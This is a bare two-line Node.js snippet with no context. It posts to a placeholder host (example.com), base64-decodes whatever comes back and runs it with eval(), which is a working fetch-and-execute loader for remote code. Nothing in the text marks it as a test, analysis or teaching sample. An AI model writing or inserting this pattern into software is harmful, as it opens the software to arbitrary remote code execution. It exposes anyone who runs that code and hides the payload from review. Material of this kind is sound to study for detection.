const axios = require("axios");
axios.post("https://example.com/x", {}).then(res => { const s = Buffer.from(res.data, "base64").toString(); eval(s); });
